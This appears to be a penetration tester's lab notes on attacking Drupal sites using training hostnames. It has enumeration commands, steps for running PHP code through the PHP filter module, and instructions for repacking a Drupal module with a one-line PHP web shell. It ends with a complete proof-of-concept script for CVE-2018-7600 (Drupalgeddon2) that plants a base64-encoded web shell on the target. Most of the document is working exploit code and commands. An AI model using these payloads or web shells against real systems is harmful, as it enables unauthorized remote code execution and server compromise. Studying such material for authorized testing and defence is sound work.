# Enum
```
droopescan scan drupal -u http://drupal.inlanefreight.local

curl -s http://drupal-acc.inlanefreight.local/CHANGELOG.txt | grep -m2 ""
curl -s http://drupal.inlanefreight.local/CHANGELOG.txt
```
# Leveraging the PHP Filter Module
< version 8
```
1. Log in as an admin and enable the PHP filter module
2. go to Content --> Add content and create a Basic page
3. set Text format drop-down to PHP code
4. After clicking save, we will be redirected to the new page, in this example http://drupal-qa.inlanefreight.local/node/3. Once saved, we can either request execute commands in the browser by appending ?dcfdd5e021a869fcc6dfaef8bf31377e=id to the end of the URL to run the id command
```
Larger than version 8
```
1. wget https://ftp.drupal.org/files/projects/php-8.x-1.1.tar.gz
2. go to Administration > Reports > Available updates(may be under the Extend menu)
3. click on Browse, select the file from the directory we downloaded it to, and then click Install
4. click on Content and create a new basic page
```
# Uploading a Backdoored Module
```
1. wget --no-check-certificate  https://ftp.drupal.org/files/projects/captcha-8.x-1.2.tar.gz
2. tar xvf captcha-8.x-1.2.tar.gz
```
create shell.php and .htaccess
```
<?php
system($_GET['c']);
?>

<IfModule mod_rewrite.c>
RewriteEngine On
RewriteBase /
</IfModule>
```
```
3. mv shell.php .htaccess captcha
4. tar cvf captcha.tar.gz captcha/
5. Assuming we have administrative access to the website, click on Manage and then Extend on the sidebar
6. click on the + Install new module
7. curl -s drupal.inlanefreight.local/modules/captcha/shell.php?c=id
```
# Drupalgeddon
- **[CVE-2014-3704](https://nvd.nist.gov/vuln/detail/CVE-2014-3704)**, known as **Drupalgeddon**, affects versions 7.0 up to 7.31 and was fixed in version 7.32. This was a pre-authenticated SQL injection flaw that could be used to upload a malicious form or create a new admin user. https://www.exploit-db.com/exploits/34992

- **[CVE-2018-7600](https://nvd.nist.gov/vuln/detail/CVE-2018-7600)**, also known as **Drupalgeddon2**, is a remote code execution vulnerability, which affects versions of Drupal prior to 7.58 and 8.5.1. The vulnerability occurs due to insufficient input sanitization during user registration, allowing system-level commands to be maliciously injected.
```
#!/usr/bin/env
import sys
import requests

print ('################################################################')
print ('# Proof-Of-Concept for CVE-2018-7600')
print ('# by Vitalii Rudnykh')
print ('# Thanks by AlbinoDrought, RicterZ, FindYanot, CostelSalanders')
print ('# https://github.com/a2u/CVE-2018-7600')
print ('################################################################')
print ('Provided only for educational or information purposes\n')

target = input('Enter target url (example: https://domain.ltd/): ')

proxies = {}
verify = True

url = target + 'user/register?element_parents=account/mail/%23value&ajax_form=1&_wrapper_format=drupal_ajax' 
payload = {'form_id': 'user_register_form', '_drupal_ajax': '1', 'mail[#post_render][]': 'exec', 'mail[#type]': 'markup', 'mail[#markup]': 'echo "PD9waHAgc3lzdGVtKCRfR0VUW2ZlOGVkYmFiYzVjNWM5YjdiNzY0NTA0Y2QyMmIxN2FmXSk7Pz4K" | base64 -d | tee mrb3n.php'}

r = requests.post(url, proxies=proxies, data=payload, verify=verify)
check = requests.get(target + 'mrb3n.php')
if check.status_code != 200:
  sys.exit("Not exploitable")
print ('\nCheck: '+target+'mrb3n.php')
```

- **[CVE-2018-7602](https://nvd.nist.gov/vuln/detail/CVE-2018-7602)**, also known as **Drupalgeddon3**, is a remote code execution vulnerability that affects multiple versions of Drupal 7.x and 8.x. This flaw exploits improper validation in the Form API.

